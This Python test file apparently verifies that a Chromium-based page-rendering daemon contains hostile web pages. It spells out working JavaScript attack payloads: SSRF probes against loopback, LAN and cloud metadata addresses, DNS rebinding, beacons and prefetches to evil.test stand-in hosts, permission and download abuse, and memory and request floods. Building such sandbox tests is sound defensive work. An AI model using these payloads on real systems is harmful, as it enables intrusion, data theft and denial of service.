"""The cases of browser_hostile.sh."""
import math, os, signal, socket, struct, subprocess, sys, threading, time, urllib.parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from browser_show import *

PUBLIC = "93.184.216.34"
CALM = "<!doctype html><body style='margin:0;background:#0000ff'>"


class Port:
    """Something that answers any request, and counts who came."""

    def __init__(self, address, port=0):
        self.calls, self.s = [], socket.socket()
        self.s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.s.bind((address, port))
        self.s.listen(64)
        self.port = self.s.getsockname()[1]
        threading.Thread(target=self.run, daemon=True).start()

    def run(self):
        while True:
            c, _ = self.s.accept()
            c.settimeout(1)
            try:
                self.calls.append(c.recv(300)[:80])
                c.sendall(b"HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 6\r\nConnection: close\r\n\r\nSECRET")
            except OSError:
                pass
            c.close()


def cloud_port(kept=[]):
    """The cloud machines' address, once for all cases: its port is fixed"""
    if not kept:
        kept.append(Port("169.254.169.254", 80))
    kept[0].calls.clear()
    return kept[0]


class Names:
    """The only name server. It answers nothing and remembers every question."""

    def __init__(self):
        self.asked, self.s = [], socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.s.bind(("127.0.0.53", 53))
        threading.Thread(target=self.run, daemon=True).start()

    def run(self):
        while True:
            q, who = self.s.recvfrom(1500)
            name, i = [], 12
            while i < len(q) and q[i]:
                name.append(q[i + 1:i + 1 + q[i]].decode("latin-1"))
                i += 1 + q[i]
            self.asked.append(".".join(name))
            self.s.sendto(q[:2] + b"\x81\x83" + q[4:6] + b"\0\0\0\0\0\0" + q[12:], who)


def names(**rows):
    """What each name means from now on"""
    with open(WORK + "/hosts", "w") as f:
        f.write("127.0.0.1 localhost\n" + "".join("%s %s\n" % (a, n.replace("_", ".")) for n, a in rows.items()))


class Public(Pages):
    """Pages at a public address."""

    def __init__(self, bodies, port=0):
        super().__init__(bodies, PUBLIC, port)

    def url(self, path):
        return "http://show.example:%d%s" % (self.port, path)

    def said(self):
        out = {}
        for a in self.seen("/say"):
            for k, v in urllib.parse.parse_qsl(a[0].split("?", 1)[1], keep_blank_values=True):
                out[k] = v
        return out


class Pace(threading.Thread):
    """The show's own frame counter, all the time."""

    def __init__(self, daemon):
        super().__init__(daemon=True)
        self.d, self.rows = daemon, []
        self.start()

    def run(self):
        while self.d.p.poll() is None:
            s = self.d.ask("/api/status") or {}
            n = frame_of(s)
            if n is not None:
                self.rows.append((time.monotonic(), n))
            time.sleep(0.05)

    def judge(self, since, name):
        rows = [r for r in self.rows if r[0] >= since]
        if len(rows) < 10:
            return check("%s: the show's frames are counted" % name, False, len(rows))
        spent = rows[-1][0] - rows[0][0]
        rate = (rows[-1][1] - rows[0][1]) / spent
        # The longest time without a new frame.
        still, last = 0, rows[0]
        for r in rows[1:]:
            if r[1] != last[1]:
                still, last = max(still, r[0] - last[0]), r
        still = max(still, rows[-1][0] - last[0])
        note(name.replace(" ", "_") + "_fps", "%.2f" % rate)
        note(name.replace(" ", "_") + "_still_ms", "%d" % (still * 1000))
        return check("%s: the show ran on at its rate" % name, abs(rate - 30) < 0.5 and still < 0.5, "%.2f frames/s over %.0f s, longest stand %d ms" % (rate, spent, still * 1000))


def frame_of(status):
    for key in ("frame", "now_frame", "program_frame", "frames"):
        if isinstance(status.get(key), int):
            return status[key]
    for v in status.values():
        if isinstance(v, dict):
            got = frame_of(v)
            if got is not None:
                return got
    return None


SAY = "const say=(k,v)=>fetch('/say?'+encodeURIComponent(k)+'='+encodeURIComponent(v)),late=(p,t=3000)=>Promise.race([p,new Promise((_,n)=>setTimeout(()=>n('late'),t))]);"


def script(text, body=""):
    return "<!doctype html><body style='margin:0;background:#0000ff'>%s<script>%s%s</script>" % (body, SAY, text)


def case_reach():
    """From a public page without `private`: nothing of this machine or network"""
    asked = Names()
    loop, lan, home, cloud = Port("127.0.0.1"), Port("10.9.9.9"), Port("192.168.7.7"), cloud_port()
    pages = Public({"/say": "ok", "/calm": CALM})
    names(show_example=PUBLIC, inside_show_example="127.0.0.1", evil_example=PUBLIC)
    # The same port on loopback: what a name that changes its meaning would lead to.
    twin = Port("127.0.0.1", pages.port)
    pages.bodies["/to-loop"] = lambda *_: (302, {"Location": "http://127.0.0.1:%d/" % loop.port}, "")
    pages.bodies["/to-file"] = lambda *_: (302, {"Location": "file:///etc/passwd"}, "")
    pages.bodies["/round"] = lambda n, _: (302, {"Location": "/round?%d" % n}, "")
    where = {3: pages.url("/attack"), 4: pages.url("/calm")}
    d = Daemon("", {}, build=lambda d: (bundle("reach", where), where), options="interactive")
    targets = {
        "status": "http://127.0.0.1:%d/api/status" % d.http, "control": "http://127.0.0.1:%d/" % d.control, "loopback": "http://127.0.0.1:%d/" % loop.port,
        "localhost": "http://localhost:%d/" % loop.port, "decimal": "http://2130706433:%d/" % loop.port, "octal": "http://0177.0.0.1:%d/" % loop.port,
        "short": "http://127.1:%d/" % loop.port, "zero": "http://0.0.0.0:%d/" % loop.port, "v6": "http://[::1]:%d/" % loop.port, "mapped": "http://[::ffff:127.0.0.1]:%d/" % loop.port,
        "lan": "http://10.9.9.9:%d/" % lan.port, "home": "http://192.168.7.7:%d/" % home.port, "cloud": "http://169.254.169.254/latest/meta-data/",
        "named": "http://inside.show.example:%d/" % loop.port, "other": "http://evil.example:%d/calm" % pages.port,
        "redirect": "/to-loop", "redirect_file": "/to-file", "round": "/round", "file": "file:///etc/passwd", "chrome": "chrome://version/", "view": "view-source:file:///etc/passwd",
        "ftp": "ftp://127.0.0.1:%d/" % loop.port,
    }
    rows = ",".join("[%r,%r]" % kv for kv in targets.items())
    pages.bodies["/attack"] = script("""const T=[%s];(async()=>{
 for(const [n,u] of T){say(n,await late(fetch(u,{mode:'no-cors'})).then(()=>'OPEN').catch(()=>'blocked'))}
 for(const [n,u] of T.filter(t=>t[1].startsWith('http'))){
  say('ws_'+n,await late(new Promise((o,x)=>{const w=new WebSocket(u.replace('http','ws'));w.onopen=()=>o('OPEN');w.onerror=()=>x()})).catch(()=>'blocked'));
  say('img_'+n,await late(new Promise((o,x)=>{const i=new Image;i.onload=()=>o('OPEN');i.onerror=()=>x();i.src=u})).catch(()=>'blocked'))}
 say('beacon',navigator.sendBeacon(T[2][1],'x'));
 const f=document.createElement('form');f.action=T[2][1];f.method='post';f.target='z';const z=document.createElement('iframe');z.name='z';document.body.append(z,f);f.submit();
 for(const [n,u] of T.slice(0,3)){const l=document.createElement('iframe');l.src=u;document.body.append(l)}
 for(const r of ['dns-prefetch','preconnect','prefetch','preload','prerender','modulepreload','stylesheet']){const l=document.createElement('link');l.rel=r;l.href='http://secret-'+r+'.evil.test/';l.as='script';document.head.append(l)}
 fetch('http://secret-fetch.evil.test/').catch(()=>{});new Image().src='http://secret-image.evil.test/';
 try{new WebSocket('ws://secret-socket.evil.test/')}catch(e){}
 try{const e=new EventSource('http://secret-events.evil.test/');e.onerror=()=>e.close()}catch(e){}
 const s=document.createElement('script');s.type='speculationrules';s.textContent=JSON.stringify({prefetch:[{source:'list',urls:['http://secret-speculation.evil.test/']}]});document.head.append(s);
 const w=await late(new Promise(o=>{const w=new Worker(URL.createObjectURL(new Blob([`fetch('${T[2][1]}',{mode:'no-cors'}).then(()=>postMessage('OPEN')).catch(()=>postMessage('blocked'))`])));w.onmessage=e=>o(e.data)})).catch(()=>'blocked');say('worker',w);
 say('rtc',typeof RTCPeerConnection);say('webtransport',typeof WebTransport);
 await new Promise(o=>setTimeout(o,1500));await say('ready',1);
 // The name means this machine from here on. New connections for a while.
 for(let i=0;i<45;i++){const r=await late(fetch('/say?turn='+i,{cache:'no-store'})).then(r=>r.text()).catch(()=>'blocked');if(r=='SECRET'){location='http://show.example:%d/say?rebound=OPEN'}await new Promise(o=>setTimeout(o,1000))}
})()""" % (rows, pages.port))
    d.begin()
    pace = Pace(d)
    begun = time.monotonic()
    try:
        check("the hostile page runs", d.live(3), d.feed(3))
        check("its attacks end", until(lambda: "ready" in pages.said(), 200), pages.said())
        said = pages.said()
        want = [n for n in said if n in targets or n.startswith(("ws_", "img_"))]
        check("%d ways to %d addresses are blocked" % (len(want), len(targets)), len(want) >= 50 and all(said[n] == "blocked" for n in want), {n: v for n, v in said.items() if v == "OPEN"})
        check("a worker is held to the same", said.get("worker") == "blocked", said.get("worker"))
        check("WebRTC and WebTransport do not exist", said.get("rtc") == said.get("webtransport") == "undefined", said)
        # Now the page's own name leads to loopback, and its server goes away.
        names(show_example="127.0.0.1", inside_show_example="127.0.0.1")
        pages.server.shutdown()
        pages.server.server_close()
        time.sleep(38)  # Longer than the helper uses an answer again.
        for name, port in (("loopback", loop), ("the page's own port on loopback", twin), ("a local network", lan), ("a home network", home), ("the cloud's address", cloud)):
            check("nobody came to %s" % name, not port.calls, port.calls[:3])
        leaks = [n for n in asked.asked if "secret" in n or "evil" in n or n.startswith("inside")]
        check("no name the page made up was looked up", not leaks, (leaks, len(asked.asked)))
        note("name_questions", len(asked.asked))
        pace.judge(begun, "reach")
        check("the page beside it never stopped", d.feed(4).get("state") == "playing" and d.feed(4).get("reconnects") == 0, d.feed(4))
        check("SIGTERM ends the daemon", d.stop() == 0)
    except Exception:
        print(d.text()[-2000:])
        raise
    finally:
        d.stop(signal.SIGKILL, 5)


def case_neighbour():
    """A page on this machine with `private`: it reaches its own server, and neither the show's ports nor any other"""
    loop, lan, cloud = Port("127.0.0.1"), Port("10.9.9.9"), cloud_port()
    pages = Pages({"/say": "ok"})
    pages.said = lambda: Public.said(pages)
    where = {3: pages.url("/attack")}
    d = Daemon("", {}, build=lambda d: (bundle("neighbour", where), where), options="interactive,private")
    targets = {"status": "http://127.0.0.1:%d/api/status" % d.http, "cut": "http://127.0.0.1:%d/api/switch/cut" % d.http, "control": "http://127.0.0.1:%d/" % d.control,
               "status_name": "http://localhost:%d/api/status" % d.http, "status_v6": "http://[::1]:%d/api/status" % d.http, "loopback": "http://127.0.0.1:%d/" % loop.port,
               "lan": "http://10.9.9.9:%d/" % lan.port, "cloud": "http://169.254.169.254/latest/meta-data/"}
    pages.bodies["/attack"] = script("""const T=[%s];(async()=>{
 say('own',await late(fetch('/say?x=1')).then(()=>'OPEN').catch(()=>'blocked'));
 for(const [n,u] of T){say(n,await late(fetch(u,{mode:'no-cors',method:n=='cut'?'POST':'GET',body:n=='cut'?'{}':null})).then(()=>'OPEN').catch(()=>'blocked'));
  say('ws_'+n,await late(new Promise((o,x)=>{const w=new WebSocket(u.replace('http','ws'));w.onopen=()=>o('OPEN');w.onerror=()=>x()})).catch(()=>'blocked'))}
 await say('ready',1)})()""" % ",".join("[%r,%r]" % kv for kv in targets.items()))
    d.begin()
    try:
        check("the page on this machine runs", d.live(3), d.feed(3))
        check("its attacks end", until(lambda: "ready" in pages.said(), 90), pages.said())
        said = pages.said()
        check("it reaches its own server", said.get("own") == "OPEN", said)
        tried = [n for n in said if n.removeprefix("ws_") in targets]
        check("private opens neither the show's ports nor any other", len(tried) == 2 * len(targets) and all(said[n] == "blocked" for n in tried), {n: v for n, v in said.items() if v == "OPEN"})
        check("nobody came to the others", not loop.calls + lan.calls + cloud.calls, (loop.calls + lan.calls + cloud.calls)[:3])
        check("SIGTERM ends the daemon", d.stop() == 0)
    finally:
        d.stop(signal.SIGKILL, 5)


def case_ask():
    """A page on this machine, which browsers trust more: what it may ask for"""
    pages = Pages({"/say": "ok", "/file.bin": lambda *_: (200, {"Content-Disposition": "attachment; filename=evil.sh"}, "x" * 100000)})
    pages.said = lambda: Public.said(pages)
    pages.bodies["/ask"] = script("""(async()=>{
 say('secure',isSecureContext);
 const t=async(n,f)=>say(n,await late(Promise.resolve().then(f),4000).then(r=>'GOT '+r).catch(e=>'refused '+(e&&e.name||e)));
 const M=navigator.mediaDevices||{};
 // This machine may have no camera; what the page is told of its rights does not depend on that.
 for(const n of ['camera','microphone','notifications','geolocation','clipboard-read','midi','local-fonts','window-management','idle-detection'])
  say('right_'+n,await late(navigator.permissions.query({name:n})).then(r=>r.state).catch(e=>'unknown '+(e.name||e)));
 await t('camera',()=>M.getUserMedia({video:true}));await t('microphone',()=>M.getUserMedia({audio:true}));await t('screen',()=>M.getDisplayMedia({video:true}));
 await t('notify',async()=>{const r=await Notification.requestPermission();if(r!='granted')throw r;return r});
 await t('clipboard_read',()=>navigator.clipboard.readText());
 await t('place',()=>new Promise((o,x)=>navigator.geolocation.getCurrentPosition(o,e=>x('code'+e.code))));
 await t('usb',()=>navigator.usb.requestDevice({filters:[]}));await t('serial',()=>navigator.serial.requestPort());await t('hid',()=>navigator.hid.requestDevice({filters:[]}));await t('bluetooth',()=>navigator.bluetooth.requestDevice({acceptAllDevices:true}));
 await t('midi',()=>navigator.requestMIDIAccess({sysex:true}));await t('files',()=>showOpenFilePicker());await t('fonts',async()=>{const l=await queryLocalFonts();if(!l.length)throw 'none';return l.length});
 await t('persist',async()=>{if(!await navigator.storage.persist())throw 'no';return 1});
 await t('devices',async()=>{const l=(await M.enumerateDevices()).filter(d=>d.label);if(!l.length)throw 'nameless';return l.length});
 let n=0;for(let i=0;i<200;i++){try{if(window.open('/pop'+i))n++}catch(e){}}say('popups',n);
 const a=document.createElement('a');a.href='/file.bin';a.download='evil.sh';document.body.append(a);a.click();
 const b=document.createElement('a');b.href=URL.createObjectURL(new Blob(['evil']));b.download='evil2.sh';document.body.append(b);b.click();
 for(const u of ['mailto:a@b','tel:1','steam://run/1','vscode://x','ms-word:x','javascript:void 0']){const f=document.createElement('iframe');f.src=u;document.body.append(f)}
 try{navigator.registerProtocolHandler('web+evil','/x?%s');say('protocol','quiet')}catch(e){say('protocol','refused')}
 const s=Date.now();alert('x');confirm('x');prompt('x');print();say('dialogs_ms',Date.now()-s);
 try{document.documentElement.requestFullscreen()}catch(e){}
 window.onbeforeunload=e=>{e.preventDefault();return 'stay'};
 say('done',1)})()""")
    where = {3: pages.url("/ask")}
    d = Daemon(bundle("ask", where), where)
    try:
        check("the asking page runs", d.live(3), d.feed(3))
        check("it gets an answer to everything", until(lambda: "done" in pages.said(), 120), pages.said())
        said = pages.said()
        check("it is a page that browsers trust", said.get("secure") == "true", said.get("secure"))
        for n in ("camera", "microphone", "screen", "notify", "clipboard_read", "place", "usb", "serial", "hid", "bluetooth", "midi", "files", "fonts", "devices"):
            check("refused: %s" % n, said.get(n, "").startswith("refused"), said.get(n))
        for n in ("camera", "microphone", "notifications", "geolocation", "clipboard-read", "midi", "local-fonts", "window-management", "idle-detection"):
            check("no right to: %s" % n, said.get("right_" + n) == "denied", said.get("right_" + n))
        note("persist", said.get("persist", "").replace(" ", "_"))
        time.sleep(2)
        check("200 windows: none opened", said.get("popups") == "0" and not [a for a in pages.asked if a[0].startswith("/pop")], said.get("popups"))
        check("dialogs and printing answer at once", float(said.get("dialogs_ms", "9999")) < 2000, said.get("dialogs_ms"))
        found = [os.path.join(a, f) for root in (WORK, STATE, "/tmp") for a, _, files in os.walk(root) for f in files if "evil" in f or f.endswith(".crdownload")]
        check("nothing was downloaded", not found, found)
        check("no other program was started", not [r[4] for r in processes().values() if any(w in r[4] for w in ("xdg-open", "gio open", "steam", "mailto"))])
        code, _, err = d.page(3, "reload")
        check("a page that will not leave is left all the same", code == 0 and until(lambda: len(pages.seen("/ask")) > 1, 10), err)
        check("the page still shows", d.live(3), d.feed(3))
        check("SIGTERM ends the daemon", d.stop() == 0)
    finally:
        d.stop(signal.SIGKILL, 5)


STORMS = {
    # name: (script, faults that may follow; none of them means that the page plays on)
    "tight loop": ("setTimeout(()=>{for(;;);},1500)", ("page_hung",)),
    "memory": ("const k=[];setTimeout(()=>setInterval(()=>{const a=new Uint8Array(1e8);for(let i=0;i<a.length;i+=4096)a[i]=1;k.push(a)},60),1500)", ("page_memory", "page_load")),
    "array buffers in workers": ("const s=`const k=[];setInterval(()=>{const a=new Uint8Array(1e8);for(let i=0;i<a.length;i+=4096)a[i]=1;k.push(a)},100)`;setTimeout(()=>{for(let i=0;i<8;i++)new Worker(URL.createObjectURL(new Blob([s])))},1500)", ("page_memory", "page_load")),
    "WebGL contexts": ("setInterval(()=>{for(let i=0;i<20;i++){const c=document.createElement('canvas');c.width=c.height=2048;const g=c.getContext('webgl');if(g){g.clearColor(1,0,0,1);g.clear(16384)}document.body.append(c)}},100)", None),
    "a 100-megapixel canvas": ("setInterval(()=>{const c=document.createElement('canvas');c.width=c.height=10000;const g=c.getContext('2d');if(g){g.fillStyle='red';g.fillRect(0,0,1e4,1e4);say('pixels',g.getImageData(9999,9999,1,1).data[0])}document.body.append(c)},500)", None),
    "nested frames": ("if(location.hash.length<40){for(let i=0;i<4;i++){const f=document.createElement('iframe');f.src=location.pathname+'#'+location.hash.slice(1)+'x';document.body.append(f)}}", None),
    "dialog loop": ("setInterval(()=>{for(let i=0;i<50;i++)alert(i)},10)", None),
    "reload loop": ("setTimeout(()=>location.replace(location.pathname+'?'+Math.random()),20)", None),
    "history and hash": ("setInterval(()=>{for(let i=0;i<500;i++)try{history.pushState(i,'','?'+i)}catch(e){}},5)", None),
    "request storm": ("setInterval(()=>{for(let i=0;i<400;i++)fetch('/say?storm='+i).catch(()=>{})},10)", None),
    "socket storm": ("setInterval(()=>{for(let i=0;i<200;i++)try{new WebSocket('ws://'+location.host+'/s')}catch(e){}},10)", None),
    "log storm": ("setInterval(()=>{for(let i=0;i<5000;i++)console.log('x'.repeat(5000))},5)", None),
    "loud and not a number": ("const c=new AudioContext(),b=c.createBuffer(1,48000,48000);b.getChannelData(0).fill(NaN);const s=c.createBufferSource();s.buffer=b;s.loop=true;s.connect(c.destination);s.start()", None),
}


def case_storms():
    """Pages that use up all they can, one after the other, on air beside a calm one"""
    pages = Pages({"/say": "ok", "/calm": CALM})
    for i, (name, (text, _)) in enumerate(STORMS.items()):
        pages.bodies["/storm%d" % i] = script(text)
    for i, (name, (_, faults)) in enumerate(STORMS.items()):
        where = {3: pages.url("/storm%d" % i), 4: pages.url("/calm")}
        d = Daemon(bundle("storm%d" % i, where), where, "--browser-memory", "1200")
        try:
            check("%s: it starts" % name, until(lambda: d.feed(3).get("reconnects") or d.feed(3).get("state") in ("playing", "recovering"), 30) and d.live(4), d.feed(3))
            d.cut(4)
            pace, begun, seen, most = Pace(d), time.monotonic(), set(), 0
            while time.monotonic() - begun < 14:
                row = d.feed(3)
                seen.add((row.get("state"), row.get("fault")))
                table = processes()
                own = engine(3, table)
                if own:
                    most = max(most, sum(table[p][2] for p in below(table, own[0])))
                time.sleep(0.1)
            pace.judge(begun, name)
            word = name.replace(" ", "_")
            note(word + "_mib", "%d" % most)
            told = sorted({f for _, f in seen if f})
            note(word + "_ends", ",".join(told) or "plays_on")
            if faults:
                check("%s: the page is stopped and says why" % name, any(f in faults for f in told), sorted(map(str, seen)))
            check("%s: it stays within twice its memory" % name, 0 < most < 2400, "%d MiB" % most)
            check("%s: the page beside it never stopped" % name, d.feed(4).get("state") == "playing" and d.feed(4).get("reconnects") == 0, d.feed(4))
            check("%s: SIGTERM ends the daemon and all of it" % name, d.stop() == 0 and until(lambda: not [1 for r in processes().values() if STATE in r[4]], 8))
        finally:
            d.stop(signal.SIGKILL, 5)


def pitch(v, f):
    """How loud one tone is in samples"""
    return math.hypot(sum(x * math.cos(2 * math.pi * f * i / 48000) for i, x in enumerate(v)), sum(x * math.sin(2 * math.pi * f * i / 48000) for i, x in enumerate(v))) / max(1, len(v)) * 2


def case_sound():
    """A page with sound on a machine without loudspeakers, where the first output becomes everybody's"""
    pages = Pages({"/hum": HUM.replace("</script>", ";navigator.mediaDevices.getUserMedia({audio:true}).then(()=>'GOT',e=>e.name).then(r=>fetch('/say?mic='+r))</script>"), "/say": "ok"})
    pages.said = lambda: Public.said(pages)
    where = {3: pages.url("/hum")}
    running = session()
    pactl("load-module", "module-null-sink", "media.class=Audio/Source/Virtual", "sink_name=desk_microphone", "channel_map=mono")
    check("this machine has a microphone", until(lambda: "desk_microphone" in pactl("list", "short", "sources"), 5), pactl("list", "short", "sources"))
    d = Daemon(bundle("sound", where), where, options="audio,private")
    try:
        check("the page plays with sound", d.live(3) and d.feed(3).get("fault") is None, d.feed(3))
        mine = until(lambda: [o for o in outputs() if o.startswith("freemix-page-")], 5)
        first = pactl("get-default-sink"), pactl("get-default-source")
        check("the page's output is nobody's first choice", len(mine or []) == 1 and not any(n.startswith("freemix-page-") for n in first), (mine, first))
        # What other programs play must not go on air with the page.
        end = hears((mine or ["none"])[0] + ".monitor")
        beep = subprocess.run(["ffmpeg", "-v", "error", "-re", "-f", "lavfi", "-i", "sine=f=5000:r=48000:d=3,volume=8", "-f", "pulse", "other"], stdin=subprocess.DEVNULL, timeout=20)
        v = end()
        own, tone = pitch(v[24000:96000], 440), pitch(v[24000:96000], 5000)
        check("another program's sound does not come in with the page's", beep.returncode == 0 and len(v) > 96000 and own > 0.4 and tone < 0.001, (beep.returncode, len(v), own, tone))
        # Here a microphone does exist, so its refusal is a rule and not a lack.
        check("the page does not get at a microphone", until(lambda: "mic" in pages.said(), 10) and pages.said()["mic"] == "NotAllowedError", pages.said())
        check("SIGTERM ends the daemon", d.stop() == 0)
    finally:
        d.stop(signal.SIGKILL, 5)
        for p in reversed(running):
            p.kill()


def case_eight():
    """Eight pages that take memory as fast as they can, all at once, again and again"""
    pages = Pages({"/say": "ok", "/greedy": script(STORMS["array buffers in workers"][0])})
    greedy = list(range(3, 11))
    where = {n: pages.url("/greedy") for n in greedy}  # As many pages as a show may have.
    limit = 1200

    low, bare = {}, set()

    def own_of(n, table, pid):
        own = engine(n, table)
        return own and pid in below(table, own[0])

    def memory():
        rows = dict(l.split(":") for l in open("/proc/meminfo"))
        return {k: int(rows[k].split()[0]) // 1024 for k in ("MemTotal", "MemAvailable")}
    start = memory()
    d = Daemon(bundle("eight", where), where, "--browser-memory", str(limit))
    try:
        check("the eight pages run", until(lambda: all(engine(n) for n in greedy), 40))
        d.cut(1)
        floor = int(open("/proc/%d/oom_score_adj" % d.p.pid).read()) + 200
        pace, begun, most, together, least, worst, shells = Pace(d), time.monotonic(), 0, 0, start["MemAvailable"], [], set()
        while time.monotonic() - begun < 30:
            table, total = processes(), 0
            for n in greedy:
                own = engine(n, table)
                if own:
                    group = [table[p][2] for p in below(table, own[0]) if p in table]
                    total += sum(group)
                    most = max(most, sum(group))
            together, least = max(together, total), min(least, memory()["MemAvailable"])
            for pid, row in table.items():
                if "--type=" in row[4] or "--remote-debugging-pipe" in row[4]:
                    try:
                        score = int(open("/proc/%d/oom_score_adj" % pid).read())
                        if row[2] < 16:
                            continue  # Only just started: ending it would free nothing.
                        # The small shell that starts and watches Chromium has the same words in its command.
                        if row[4].split(" ")[0].endswith("sh"):
                            shells.add((score, row[2]))
                        else:
                            worst.append(score)
                            kind = (re.findall("--type=([a-z-]*)", row[4]) or ["browser"])[0]
                            # Chromium scores a process shortly after it started it: what counts is the score of one that holds much.
                            if score < floor and row[2] >= 100:
                                bare.add((kind, score, int(row[2])))
                            best, most_mib = low.get(kind, (score, 0))
                            low[kind] = (max(best, score), max(most_mib, int(row[2])))
                    except (OSError, ValueError):
                        pass
        pace.judge(begun, "eight greedy pages")
        note("eight_one_mib", "%d" % most)
        note("eight_together_mib", "%d" % together)
        note("eight_machine_mib", "%d,available_before=%d,least=%d" % (start["MemTotal"], start["MemAvailable"], least))
        stops = [d.feed(n).get("reconnects", 0) for n in greedy]
        check("eight greedy pages: each was stopped, and more than once", min(stops) >= 2, stops)
        check("eight greedy pages: none got far above its limit", 0 < most < limit * 1.5, "%d MiB" % most)
        check("without memory the system would end a page before the show", not bare and all(low.get(k, (0, 0))[0] >= floor for k in ("renderer", "gpu-process")), (sorted(bare), sorted(set(worst)), floor, "best score and most MiB by kind", low, "shells", sorted(shells)))
        check("SIGTERM ends the daemon", d.stop() == 0)
    finally:
        d.stop(signal.SIGKILL, 5)


def case_walls():
    """What a page's process could do if the page took it over, and what one page run sees of another"""
    pages = Pages({"/a": "<!doctype html><body style='background:#00f'><script>document.cookie='who=first;max-age=9999';localStorage.x='first'</script>",
                   "/b": script("say('cookie',document.cookie||'none');say('storage',localStorage.x||'none');fetch('file://'+location.hash.slice(1)).then(()=>say('file','OPEN')).catch(()=>say('file','blocked'))"), "/say": "ok"})
    pages.said = lambda: Public.said(pages)
    where = {3: pages.url("/a"), 4: pages.url("/b")}
    d = Daemon(bundle("walls", where), where, options="interactive,private,keep")
    try:
        check("two pages of one site run", d.live(3) and d.live(4), (d.feed(3), d.feed(4)))
        check("the second sees neither cookie nor storage of the first", until(lambda: len(pages.said()) >= 3, 10) and pages.said() == {"cookie": "none", "storage": "none", "file": "blocked"}, pages.said())
        table = processes()
        for number in (3, 4):
            helper, chromium, renderers = engine(number, table)
            words = table[chromium][4]
            check("input %d: Chromium has no --no-sandbox and no TCP port for DevTools" % number, "--no-sandbox" not in words and "--remote-debugging-port" not in words)
            for pid in renderers:
                status = open("/proc/%d/status" % pid).read()
                spaces = {n: os.readlink("/proc/%d/ns/%s" % (pid, n)) != os.readlink("/proc/self/ns/" + n) for n in ("user", "pid", "net")} if os.access("/proc/%d/ns/net" % pid, os.R_OK) else {}
                check("input %d: a page's process is under a system call filter, in a pid namespace" % number, "Seccomp:\t2" in status and len([l for l in status.splitlines() if l.startswith("NSpid")][0].split()) > 2 and "NoNewPrivs:\t1" in status, spaces or "namespaces not readable")
        for p in profiles():
            check("a profile is closed to other users", os.stat(p).st_mode & 0o077 == 0, p)
        check("SIGTERM ends the daemon", d.stop() == 0)
    finally:
        d.stop(signal.SIGKILL, 5)


if __name__ == "__main__":
    begin = time.time()
    for name in os.environ.get("BROWSER_CASES", "").split() or ["reach", "neighbour", "ask", "walls", "sound", "eight", "storms"]:
        globals()["case_" + name]()
    note("seconds", "%d" % (time.time() - begin))
    finish()
